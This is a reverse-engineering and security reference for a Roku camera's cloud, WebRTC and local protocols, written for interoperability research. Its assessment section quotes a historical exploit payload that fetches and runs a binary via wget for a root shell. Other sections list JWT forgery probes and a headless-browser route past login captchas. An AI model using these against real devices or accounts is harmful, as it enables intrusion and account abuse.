# Roku Smart Home — Reverse Engineering Specification

**Complete protocol, API, and security reference for the Roku Smart Home platform**
(Wyze-derived hardware/cloud), derived from live probing, APK decompilation, web
app JS analysis, and vendor security literature.

**Research target:** Roku Indoor Camera SE (CS1000X) · fw `FD7.20E00085A` (v7.2.0)
**Research window:** 2026-12-18 → 2026-12-19
**Status:** All findings verified against live systems unless marked otherwise.

---

## Table of Contents

1. [Platform Overview](#1-platform-overview)
2. [Device Inventory & Identification](#2-device-inventory--identification)
3. [Cloud API — Web (my.roku.com/smarthome)](#3-cloud-api--web-myrokucomsmarthome)
4. [WebRTC Streaming Protocol](#4-webrtc-streaming-protocol)
5. [Signaling JWT — Trust Anchor](#5-signaling-jwt--trust-anchor)
6. [Local Device Surface (LAN)](#6-local-device-surface-lan)
7. [Mobile App Protocol Stack (TUTK/Gwell)](#7-mobile-app-protocol-stack-tutkgwell)
8. [Command & Control Plane (Aspen WebSocket)](#8-command--control-plane-aspen-websocket)
9. [Camera Function Map (CS1000X)](#9-camera-function-map-cs1000x)
10. [Security Assessment](#10-security-assessment)
11. [Bridge Design Notes](#11-bridge-design-notes)
12. [Documented Dead Ends](#12-documented-dead-ends)

---

## 1. Platform Overview

Roku Smart Home is a **rebranded Wyze Labs** product line (Wyze-derived hardware,
firmware lineage, and cloud architecture) sold under the Roku brand since 2022.
Devices are registered to **Roku's own cloud** — Wyze credentials/libraries cannot
authenticate to them, and Roku firmware is not cross-flashable with Wyze firmware.

Two distinct device generations exist:

| Generation | Example models | Cloud | Local port | Streaming stack |
|---|---|---|---|---|
| **v3-era** (older Wyze v3-derived) | CS1000X, CS1000, CW1000, CF1000, DS1000 | Roku (Wyze-compatible API shape) | TCP **8888** | TUTK/Kalay + Wyze-heritage KEX (mobile), **WebRTC** (web) |
| **Gwell/IoTVideo** (newer "OG") | CAM-1, SCS11X, CP1000 | Roku via Wyze `mars` service | UDP-only (dynamic) | Gwell IoTVideo P2P, KCP over UDP, RC5 frames |

This document focuses on the **v3-era camera (CS1000X)** with notes on the newer
stack where relevant.

### Hardware (CS1000X / CS1000R)

| Component | Value |
|---|---|
| SoC | Ingenic T31X |
| Image sensor | GC2053 (1080p) |
| Wireless | AltoBeam ATBM6031 (2.4 GHz) |
| Flash | 16 MB SPI |
| Secure boot | **Enabled** |
| UART | Accessible (GND/TX/RX/5V header on main board) |
| FCC ID | 2AUIUWYZECP2A (shares Wyze Cam Pan v2 filing) |

Open-source firmware: [Thingino](https://thingino.com) lists the camera as a known
platform (`thingino.com/cameras/133`), with `secure boot: true` and no published
SD-card installer at time of research. Active porting tracked in
[thingino-firmware#1279](https://github.com/themactep/thingino-firmware/issues/1279).

---

## 2. Device Inventory & Identification

### Device object shape (`/leaves`)

```json
{
  "accountId": "<ACCOUNT_UUID>",
  "device": {
    "id": "S0S2136V71A6C53A111F",          // 20-char TUTK UID (also p2pID)
    "name": "Living room camera",
    "model": "CS1000X",
    "macAddresses": ["<CAMERA_MAC>"],
    "ssid": <SSID>,
    "localIp": "<CAMERA_LAN_IP>",
    "type": "camera",
    "firmwareVersion": "FD7.20E00085A",
    "partnerDeviceId": "<CAMERA_MAC>",
    "partnerId": "ROKU",
    "userId": "<accountId>",
    "timezone": "America/Boise",
    "supportedCommands": [...],
    "supportedStateEvents": [...],
    "supportedSettings": {...}
  },
  "state": {...},
  "id": "S0S2136V71A6C53A111F"
}
```

### Device UID formats

- TUTK UID: 20 uppercase alphanumeric (e.g. `S0S2136V71A6C53A111F`)
- MAC: 12 hex no separators (e.g. `<CAMERA_MAC>`)
- Gwell deviceId: `CAM-1_<MAC>` or numeric TID (see §7)

---

## 3. Cloud API — Web (my.roku.com/smarthome)

Base URL: `https://my.roku.com/smarthome`

### Authentication

| Property | Value |
|---|---|
| Mechanism | `ks.session` HTTP cookie (HttpOnly, Secure) |
| Acquisition | Browser login at `https://my.roku.com/signin` |
| Renewal | **Every API response re-issues the cookie with a fresh 365-day expiry** |
| Persistence | One manual login → effectively permanent if used ≥ yearly |
| CSRF | `GET /smarthome/api/v1/csrf` → `{"csrf": "..."}`; sent as `csrf-token` header on state-changing requests |
| Login API | `POST /signin/api/auth/1/login` — body `{email, password, rememberMe, isCaptchaV3, action:"sign_in", timezone}`; protected by **reCAPTCHA Enterprise** (sitekeys: `6LPweaaOLGdWeBDwL4vkuDEPE4KThdRSSCS8g19OlA`, `6LgDYlSZFMIluG87Q8PYZm85oxXhZZPJLmei0dEMg2`, `6LxwEZY6dJ2IOEeYNPkCaSbURcb1ko0duYPxz5N3Qa`) and Cloudflare bot management |

Programmatic login is captcha-gated. Practical auth paths:
1. Browser (manual, once) — cookie persists ~forever with use
2. Playwright headless with the login form (captcha auto-passed by v3 scoring, or fall back)
3. Mobile app mitmproxy capture (harder; cert pinning)

### Endpoints (verified)

| Method | Path | Purpose |
|---|---|---|
| `GET` | `/smarthome/api/v1/leaves` | Full device list + state + capabilities |
| `GET` | `/smarthome/api/v1/leaves/{leafId}` | Single device (404 without trailing-slash variant handling) |
| `GET` | `/smarthome/api/v1/leaves/{leafId}/streams?leafType=camera` | Mint WebRTC session (see §4) |
| `POST` | `/smarthome/api/v1/signaling` | SDP offer/answer proxy to webrtc-service |
| `GET` | `/smarthome/api/v1/csrf` | Fresh CSRF token |
| `GET` | `/smarthome/api/v1/leaves/{id}/...` | (unverified) per-resource subresources |
| WSS | `wss://aspen-sockets.aspen.msc.roku.com/v1/socket` | Command/control + state events (see §8) |
| `POST` | `/signin/api/auth/1/login` | (see above) |

### Rate limits

None observed: 5 back-to-back `/streams` calls → all `200`, ~1 s each, distinct
sessions each time.

### Headers

```
Cookie: ks.session=<value>; ...
csrf-token: <from /csrf>          # state-changing requests
x-request-id: <uuid4>             # per-request trace
Authorization: Bearer <JWT>       # /signaling only (the camera-session token)
Content-Type: application/json
Origin: https://my.roku.com
```

---

## 4. WebRTC Streaming Protocol

### Session mint

```
GET /smarthome/api/v1/leaves/{leafId}/streams?leafType=camera
```

Response (one element array):

```json
{
  "sessionId": "webrtc-8bd550c1-6d32-42a8-972e-df40a22ef8d8",
  "signalingUrl": "https://webrtc-service.aspen.rokuapi.net/v1/signaling?session=<sessionId>&token=<JWT>",
  "signalToken": "<JWT>",
  "deviceId": "S0S2136V71A6C53A111F",
  "servers": [
    {
      "url": "turn:turn.us-west-2.aspen.msc.roku.com:3478",
      "username": "<unix-ts>:<accountId>_<sessionId>_client",
      "credential": "<REST-generated secret>"
    }
  ]
}
```

- **JWT TTL: 60 s** (`exp = iat + 60`), enforced server-side with ~30–90 s leeway
  (`401 Jwt is expired` observed at +94 s; accepted at +27 s).
- TURN credentials are REST-style (time-limited, username-embedded expiry).
- Token is minted per call; two calls never share a token.
- **No rate limit** on minting.

### Signaling

Two equivalent POST targets:

1. **Proxy route (browser context):**
   `POST https://my.roku.com/smarthome/api/v1/signaling`
   Headers: `Authorization: Bearer <signalToken>`, `csrf-token: <fresh>`, `x-request-id`
2. **Direct (headless/bridge context — verified working):**
   `POST https://webrtc-service.aspen.rokuapi.net/v1/signaling?session=<sessionId>&token=<JWT>`
   Headers: `Authorization: Bearer <signalToken>`, `Content-Type: application/json`

Body (both):

```json
{
  "signalingUrl": "<signalingUrl from mint>",
  "remotePayload": {
    "action": "offer",
    "deviceId": "<device UID>",
    "sdp": "<offer SDP string>"
  }
}
```

Response:

```json
{"deviceId": "...", "action": "answer", "sdp": "<answer SDP>"}
```

Other `remotePayload.action` values: `candidate` (trickle), with the candidate
string in a `candidate` field.

### Observed camera answer SDP (LAN offer)

```
v=0
o=lt 1797669882026781627 1 IN IP4 127.0.0.1
s=webrtc-46d9bb0b-5a62-4c5d-b471-30f32fc6e02e
t=0 0
a=msid-semantic: WMS *
a=group:BUNDLE 0
m=video 39726 UDP/TLS/RTP/SAVPF 96
c=IN IP4 <CAMERA_LAN_IP>                        ← camera's LAN IP in c= line
a=candidate:607A143E4D7974FD633DDE098ED8D94E 1 udp 2130706431 <CAMERA_LAN_IP> 39726 typ host
a=candidate:CBEF30A72CD9BF1536A163CEAA99909A 1 udp 1694498815 24.117.204.197 39726 typ srflx
a=mid:0
a=sendonly
a=rtcp-mux
a=rtcp-rsize
a=rtpmap:96 H264/90000
a=fmtp:96 level-asymmetry-allowed=1;packetization-mode=1;profile-level-id=42e01f
a=ssrc:3597552013 cname:d2aaa927cb57df3eead258d19721cb18
a=fingerprint:sha-256 20:52:4D:B8:5D:F6:5B:E6:6C:94:70:F4:8D:D7:46:77:2C:28:BD:85:94:E9:94:44:FE:1E:25:30:AE:D5:AE:7B
a=setup:active
a=ice-ufrag:addb02c1616b7fd7
a=ice-pwd:a32bc2810febca5760027a397cf6882e4847
```

Key observations:

- **LAN-direct capable:** camera offers `typ host` candidate on its LAN IP with the
  highest ICE priority (2130706431). Same-LAN peers select it → media never leaves
  the LAN. Only signaling touches cloud.
- **`supportsLocal: true`** on the `webrtc_stream` command confirms this is intended.
- Codec: H.264, packetization-mode 1, baseline-ish profile `42e01f`.
- `a=setup:active` → camera is DTLS client.
- Fingerprint is **ephemeral per-session** (self-generated during DTLS handshake);
  there is no device identity certificate.
- Video-only answer observed for a video+audio offer; audio may require separate
  negotiation or the camera answers audio transceivers as inactive.

### Session lifecycle

| Event | Behavior |
|---|---|
| Two concurrent offers, one token | Camera **collapses** into one session (same `s=` line and same `ice-ufrag` in both answers). Last offer wins. |
| New offer while session active | Replaces previous session |
| Multiple simultaneous viewers | Not supported via one token; untested with two tokens |
| Token expiry during active media | Irrelevant — signaling is only used during ICE/DTLS setup; established SRTP flow persists |
| Reconnect | Fresh `/streams` mint + signaling exchange |

---

## 5. Signaling JWT — Trust Anchor

### Structure

Header:

```json
{"alg": "RS256", "kid": "Q-20260401-1775063126", "typ": "JWT"}
```

Payload:

```json
{
  "device": "S0S2136V71A6C53A111F",
  "session_id": "webrtc-d43b5713-aef3-4894-ba46-ba144298ad30",
  "sub": "WebRTC",
  "iss": "webrtc-service.aspen.svc.cluster.local",
  "exp": 1797671585,
  "iat": 1797671525
}
```

Signature: **128 bytes = RSA-1024 modulus** (weaker than the RSA-2048 expected in
2026; factoring infeasible today but this key size is on the "phase out" list).
`kid` embeds a rotation date (`20260401`), implying quarterly rotation; the server
resolves keys via JWKS (`401 Jwks doesn't have key to match kid or alg` on unknown
kid/alg combos).

### Server-side validation behavior (probed)

| Input | Response |
|---|---|
| `alg=none` | `401 Jwt is not in the form of Header.Payload.Signature with two dots and 3 sections` |
| `alg=none` keeping real sig | `401 Jwt header [alg] is not supported` |
| Payload tampered (exp +30 d), real sig | `401 Jwt verification fails` |
| `alg=HS256` downgrade, valid exp | `401 Jwks doesn't have key to match kid or alg` |
| `alg=HS256` with expired-looking exp | `401 Jwt is expired` (exp checked before HMAC verify) |
| Empty signature | `401 not in the form...` |
| Expired (+94 s) | `401 Jwt is expired` |
| Expired (+8/+20/+27 s) | **accepted** — leeway window ≈ 30–90 s |
| Token from session A + session B URL | **accepted** — token is device-scoped, not URL-bound |

**Verdict:** no forgery, tampering, downgrade, or replication path. The Roku
private signing key is the trust anchor and lives server-side. Tokens are only
obtainable via the legitimate `/streams` mint.

---

## 6. Local Device Surface (LAN)

### Port scan (CS1000X, full TCP 1–65535 connect scan + UDP probes)

| Port | State | Service |
|---|---|---|
| TCP 8888 | **open** | Wyze/Roku local SDK — proprietary key-exchange |
| TCP 80, 443, 554, 8554, 1935, all others | closed | — |
| UDP 32761 (TUTK IOTC), 8899 (Gwell discovery), 51701, 1900 | silent | no responses to any probe |
| ICMP | responds to ping |

### TCP 8888 — local key-exchange protocol

Frame format (empirically derived):

```
[u16 length][0x81][msg_type][seq][ASCII message][NUL]
length = total_bytes - 2 (i.e., counts everything after the length field)
```

Banner on connect (deterministic):

```
00 22 81 13 be "Start Key Exchange Handshaking" 00
```

Failure response (any well-formed type-0x11 client response, any body size 0–256 B):

```
00 23 81 10 bf "Key Exchange Handshaking Failed" <junk byte>
```

The trailing byte is uninitialized stack memory — distribution over 15 identical
requests: `0x00` ×12, `0xc0` ×1, `0x63` ×2. It is **not** an error code, not a
checksum, not derived from input.

Probe matrix: msg types `0x00–0x3f` with bodies 0–256 B (zeros, ECDH-looking
prefixes `02/03/04`, length-prefixed forms, JSON, hex ASCII) — **all** receive the
identical failure frame. No other message type produces a different response.

The KEX is the local face of the TUTK/Gwell stack (see §7) and requires the
per-device **ENR** key to complete. Blind probing is a dead end; the client
implementation must be replicated with real credentials.

### TLS

Absent. TLS ClientHello to 8888 → `WRONG_VERSION_NUMBER`. No TLS on any port.
The WebRTC DTLS fingerprint is ephemeral per-session — **the camera has no
certificate**.

---

## 7. Mobile App Protocol Stack (TUTK/Gwell)

From decompiling `com.roku.rokuhome` v3.8.0.603 (jadx) and corroborating against
public TUTK research (`seydx/tutk_wyze`, `PedroLabrador/wyze-og-re`).

### Credentials

| Credential | Source |
|---|---|
| `p2pID` / UID | Cloud device list (`home_page/get_object_list` → device params `p2p_id`) |
| `ENR` (per-device secret) | Cloud device list (`enr` field). **Not** exposed via the web `/leaves` API. |
| MAC | Cloud device list |
| `authKey` | Computed: `Base64(SHA256(ENR + MAC_UPPER)[0:6])` with `/`→`9`, `+`→`Z`, `=`→`A` |
| `accessId` / `accessToken` | `POST wyze-mars-service.wyzecam.com/plugin/mars/v2/regist_gw_user` (newer stack) |

### Connect flow (`TUTKAVClient.connect`)

```java
// decompiled control flow
sidTemp = IOTCAPIs.IOTC_Get_SessionID();
if (dtls) {
    St_IOTCConnectInput in = new St_IOTCConnectInput();
    in.authenticationType = 0;
    in.authKey = getAuthKey(getDeviceMac(), pwd /* = ENR */);
    in.timeout = 0;
    ret = IOTCAPIs.IOTC_Connect_ByUIDEx(uid, sidTemp, in);
} else {
    ret = IOTCAPIs.IOTC_Connect_ByUID_Parallel(uid, sidTemp);
    if (ret == -68 || ret == -69) { /* fallback to DTLS path */ }
}
// then: IOTC_Session_Check_Ex → avClientStart (AV login) → K-command auth → media
```

`getAuthKey` (decompiled, exact):

```java
String input = pwd + mac.toUpperCase();           // ENR first, then uppercase MAC
byte[] digest = SHA-256(input.getBytes());
byte[] first6 = digest[0:6];
String authKey = Base64(first6, NO_WRAP)           // standard alphabet
                   .replace('/', '9').replace('+', 'Z').replace('=', 'A');
```

### DTLS

| Parameter | Value |
|---|---|
| Version | DTLS 1.2 |
| Cipher suite | `TLS_ECDHE_PSK_WITH_CHACHA20_POLY1305_SHA256` (0xCCAC) |
| PSK identity | `AUTHPWD_admin` |
| PSK | `SHA256(ENR)` truncated at first `0x00` byte (C-string semantics) |
| Curve | X25519 |

### K-command authentication (post-DTLS, application layer)

| Cmd | Direction | Purpose |
|---|---|---|
| K10000 | client→cam | Auth request, JSON `{"cameraInfo":{"audioEncoderList":[137,138,140]}}` |
| K10001 | cam→client | 16-byte challenge, XXTEA-encrypted; status byte selects key: `1` = 16×`0xFF`, `3` = `ENR[0:16]`, `6` = double-decrypt `ENR[0:16]` then `ENR[16:32]` |
| K10002 | client→cam | Decrypted challenge + 4-byte session id + video/audio flags |
| K10003 | cam→client | JSON result: `connectionRes`, firmware, MAC, model, channel grants |

K-command control: `K10010` (media start/stop: 1=video, 2=audio, 3=intercom,
4=RDT), `K10056` (resolution/frame size + bitrate + fps).

### AV frame layer

- Channels: `0x03` audio, `0x05` I-video, `0x07` P-video
- Header sizes: 28 B (cont/end) or 36 B (start/startalt/endext), magic `0x507E`
- FRAMEINFO (40 B RX) appended to End packets: codec id (`0x4E` H.264, `0x50`
  H.265, `0x89` G.711µ, `0x90` AAC-Wyze), keyframe flag, fps, frame_size,
  timestamp (s + µs), payload size, frame no, device MAC
- Reassembly by `(channel, frame_no)` with `pkt_total`/`pkt_idx`

### Newer Gwell stack (CAM-1/OG) — summary

Transport is **KCP over UDP** (zero open TCP ports), frames RC5-32/6/8-encrypted
with an 8-byte header-derived key (obfuscation, not security), LAN discovery via
28-byte plaintext probe to `:8899` (magic `0x70`, type `0x02`) with 138-byte
cleartext reply carrying the camera's P2P port, MAC, and `wyze_id`. Full byte-level
spec in the cited public repos. The CS1000X does **not** use this stack.

### Local 8888 KEX (mobile-app LAN path)

The phone maintains a long-lived TCP connection to `camera:8888` while streaming
(verified via `/proc/net/tcp`: `ESTABLISHED phone→<CAMERA_LAN_IP>:8888`). The KEX
("Start Key Exchange Handshaking") is the local gate to the same TUTK/Gwell media
session the mobile app runs. Requires the per-device ENR — same trust anchor as
the cloud path. Not implementable without ENR.

---

## 8. Command & Control Plane (Aspen WebSocket)

```
WSS wss://aspen-sockets.aspen.msc.roku.com/v1/socket
Auth: ks.session cookie (browser) — same session as REST
```

Send command frame:

```json
{
  "id": 1,
  "type": "send_command",
  "payload": {
    "leafId": "S0S2136V71A6C53A111F",
    "leafType": "device",
    "command": {"command": "power", "parameters": {"power": "on"}}
  }
}
```

State-change events arrive unsolicited on the same socket; `state` in `/leaves`
reflects the latest event per trait with `updated` timestamp and `eventId`.

Observed live connection from the mobile app: `aspen-sockets` host contacted over
TLS alongside streaming; the web app keeps a persistent socket for all device
classes (plugs, bulbs, cameras).

---

## 9. Camera Function Map (CS1000X)

From `/leaves` device object (authoritative, live-verified):

### Commands

| Command | Parameters (inferred/observed) | Notes |
|---|---|---|
| `power` | `{power: "on"\|"off"}` | standby control |
| `reboot` | — | |
| `force_firmware_check` | — | |
| `factory_reset` | — | destructive |
| `webrtc_stream` | `{supportsLocal: true, supportsTrickle: true}` | the streaming path |
| `activity` | — | event/clip retrieval |
| `siren` | `{siren: "on"\|"off"}` | |
| `eject_storage` | — | SD card unmount |
| `format_storage` | — | destructive |
| `camera_timelapse` | — | |
| `get_state` | — | |
| `thumbnail` | — | capture still |

### State events (subscriptions via socket)

`power`, `wifi`, `siren`, `storage`, `online`

Observed state payloads: `wifi {strength: -40, speedtestKBps: 39315}`,
`online {online: true}`, `siren {siren: "off"}`, `activity {imageUrl (S3
presigned, 300 s), resolution: [640,360], objectsDetected: [{type: motion, box,
frameIndex}], trigger}`, `thumbnail {assetId, imageUrl, storedAt: "hv"}`.

### Settings (key / type / constraint)

| Setting | Key | Type | Constraint |
|---|---|---|---|
| `audioDetection` | 18 | bool | |
| `audioDetectionEvents` | 20 | bitpack | sound_smoke_alarm, sound_co_alarm, other |
| `audioDetectionSensitivity` | 19 | int | -1 … 101 |
| `motionDetection` | 15 | bool | |
| `motionDetectionEvents` | 22 | bitpack | person, package, pet, dog, cat, vehicle, box, car, face, other |
| `motionDetectionSensitivity` | 16 | int | -1 … 101 |
| `motionDetectionZone` | 17 | cellGrid | 16×9 |
| `motionDetectionZoneEnable` | 21 | bool | |
| `nightVisionConditions` | 13 | string | dusk, dark |
| `nightVisionDistance` | 14 | string | off, near, far |
| `nightVisionMode` | 12 | string | off, on, auto |
| `recordAudio` | 9 | bool | |
| `sdCardRecording` | 23 | bool | |
| `sdCardRecordingMode` | 7 | string | |
| `shouldUploadMedia` | — | bool | |
| `statusLight` | — | bool | |
| `timezoneAuto` / `timezoneName` | — | bool/string | |
| `videoOverlayFlags` | — | — | |
| `videoRotation` | — | — | |

---

## 10. Security Assessment

### Patched vulnerabilities (CVE-2023-6321/6322/6323/6324 — ThroughTek Kalay)

Bitdefender (May 2024) documented a chain for the **Roku Indoor Camera SE**:

1. **CVE-2023-6323** — TUTK SDK doesn't verify message authenticity; spoof
   `0x1008` "connect to alternate P2P server" on UDP 32761 → camera leaks its
   `AuthKey` (e.g. `uYTDh1JZ`, random per device).
2. **CVE-2023-6324** — empty-buffer PSK identity → known `SHA256("")` → DTLS
   session without the secret.
3. **CVE-2023-6322** — stack overflow in IOCTL `0x284C` (motion-detection zone);
   178-byte stack slices vs 255-byte copy → ROP gadget calling
   `exec_shell_sync(cmd)` (44-char limit), e.g. `cd /tmp;wget 10.0.0.1/q;chmod +x q;./q`
   → **root shell** (`uid=0(root)`, Linux 3.10.14 `isvp_swan_1.0`).

**Fixed in firmware 3.0.2.7095 (2024-01-26).** Current shipping versions (6.x, 7.x)
are patched; the chain is historical. Whitepaper:
`Bitdefender-PReport-roku-7745.pdf`.

### Current posture

| Surface | Assessment |
|---|---|
| Cloud signaling JWT | RS256/RSA-1024, proper library, alg allow-list, JWKS, leeway-bounded exp. **No forgery path.** RSA-1024 is below modern recommendations and quantum-fragile long-term (Shor needs ~2–3 M physical qubits; IBM public QPUs are at ~156 and not fault-tolerant). Quarterly `kid` rotation limits blast radius. |
| Local 8888 KEX | Undocumented proprietary protocol; requires per-device ENR (cloud-held). No auth bypass found by probing. |
| Cloud API | Cookie-based; ks.session renew-on-use (365 d). Login captcha-gated (reCAPTCHA Enterprise + Cloudflare). |
| Device TLS | None (no cert, no TLS server). Trust derives from cloud JWT + WebRTC ephemeral DTLS. |
| Firmware updates | Mandatory auto-update; signed SD-card update files (`eddsa_verify` in U-Boot `cmd_sdupdate.c` — Wyze v3 heritage). Custom `demo*.bin` rejected (`sigh verify fail`); U-Boot boots any flash content though (signature only gates SD-update path). |

### Post-quantum note

RSA-1024 falls to a mature cryptographically-relevant quantum computer
(~2–3 M error-corrected physical qubits). No public QPU (IBM Heron: 156 physical
qubits) is close; IBM's fault-tolerance roadmap targets ~2029–2033. Session tokens
(60 s TTL) are not harvest-decrypt targets; recorded SRTP media uses ephemeral
(EC)DH — the actual HNDL surface. Expect vendor migration to PQC or RSA-4096 well
before Q-day.

---

## 11. Bridge Design Notes

Verified architecture for a headless LAN bridge (RTSP/HLS re-serve of the camera):

```
[one-time] Playwright/manual login → ks.session cookie (renews on use, ~permanent)

[per stream start — one cloud call]
  GET /smarthome/api/v1/leaves/{id}/streams?leafType=camera
    → sessionId, signalingUrl, signalToken (60 s TTL), TURN creds

[signaling — direct, headless-verified]
  POST https://webrtc-service.aspen.rokuapi.net/v1/signaling?...
    Authorization: Bearer <signalToken>
    body: {signalingUrl, remotePayload:{action:"offer", deviceId, sdp}}
    → answer SDP (contains camera host candidate on LAN IP)

[ICE/DTLS]
  aiortc with TURN from `servers`; camera offers host candidate at top priority
  → same-LAN peers pick local path; media never leaves LAN

[media]
  SRTP → H.264 (PT 96) → demux via aiortc track → remux (PyAV/ffmpeg)
  → RTSP (mediamtx) / HLS / file
```

Design constraints discovered:

- **Single active session per device** — new offer replaces the old one.
- **Token reuse within TTL is safe** (device-scoped), but minting is free and
  unlimited, so refresh per attempt.
- **Media outlives token expiry** — signaling is only needed during handshake.
- **No rate limit** on minting; ~1 s per call.
- CSRF only needed on the my.roku.com proxy route; direct signaling needs only the
  Bearer token.
- Camera answers `video` transceivers `sendonly`; audio transceiver may need
  explicit negotiation (`direction: "recvonly"` for audio too, or offer both).

---

## 12. Documented Dead Ends

Failures recorded so future work doesn't repeat them:

| Attempt | Result |
|---|---|
| Blind-probe TCP 8888 KEX (types 0x00–0x3f, bodies 0–256 B, ECDH prefixes, JSON, length-prefixed) | Uniform `Key Exchange Handshaking Failed`; trailer byte is uninitialized stack. Dead end without ENR + client implementation. |
| TLS to camera (8888/443/8443/9443) | No TLS server exists on device. |
| UDP discovery (TUTK 32761 transcode probe, Gwell 8899 probe per wyze-og-re, SSDP, broadcast variants) | Silent — CS1000X is the v3-era stack, not Gwell; TUTK UDP discovery expects the cloud-coordinated flow. |
| Wyze firmware cross-flash | wz_mini_hacks ignores SD update (creates `rebootlog` only); Wyze Discord confirms firmware incompatible both directions. |
| Wyze cloud on Roku hardware | Devices registered to Roku cloud; Wyze auth cannot see them. |
| `adb backup` of mobile app | `allowBackup=false` — 47-byte empty payload. |
| `run-as` on mobile app | Not debuggable (flags=0x0). |
| Direct signaling POST from Python (first attempt) | Timed out with malformed/minimal SDP framing — fixed by sending proper JSON body; direct POST **works**. |
| Browser CORS to webrtc-service | `204` to preflight but no ACAO headers — cross-origin blocked from browser; irrelevant for non-browser clients. |
| JWT forgery (alg=none, HS256 downgrade, payload tamper, empty sig) | All rejected; see §5. |
| Programmatic login via raw curl | Cloudflare 403 (bot detection); Playwright needed for login flow. |
| Fetching ENR from web API | Not present in `/leaves` — ENR only exposed via mobile-app cloud API shape. |

---

## Appendix A — Reproduction environment

```
# Python deps
pip install aiortc websockets roku-smarthome aiohttp httpx playwright

# Playwright browser
python3 -m playwright install chromium

# Session cookie
# Manual: log into https://my.roku.com/smarthome, DevTools → Network → filter "leaves"
#         → copy Cookie header → roku-smarthome login (saves to ~/.config/roku-smarthome/cookies.json)
```

## Appendix B — Related public research

- `seydx/tutk_wyze` — full TUTK/IOTC protocol reference (OLD TransCode + NEW 0xCC51)
- `PedroLabrador/wyze-og-re` — Gwell IoTVideo P2P stack, wire-verified (RC5, KCP, LAN discovery)
- `addition-official/roku-smarthome` — Python client for the web API (plugs/bulbs/cameras-state)
- `gtxaspec/wz_mini_hacks` — Wyze firmware modding; discussions #379 (Roku cam) and #633 (v3 firmware internals, U-Boot `eddsa_verify`)
- Bitdefender — *Vulnerabilities Identified in Roku Indoor Camera SE* (CVE-2023-6321/22/23/24)
- `themactep/thingino-firmware#1279` — Roku camera Thingino port (secureboot)

## Appendix C — Legal

Research conducted against hardware and accounts owned by the researcher.
Unofficial — not affiliated with Roku, Wyze, or ThroughTek. Published for
interoperability and security research under applicable law (DMCA §1201
interoperability exemptions; UK/EU equivalent provisions).
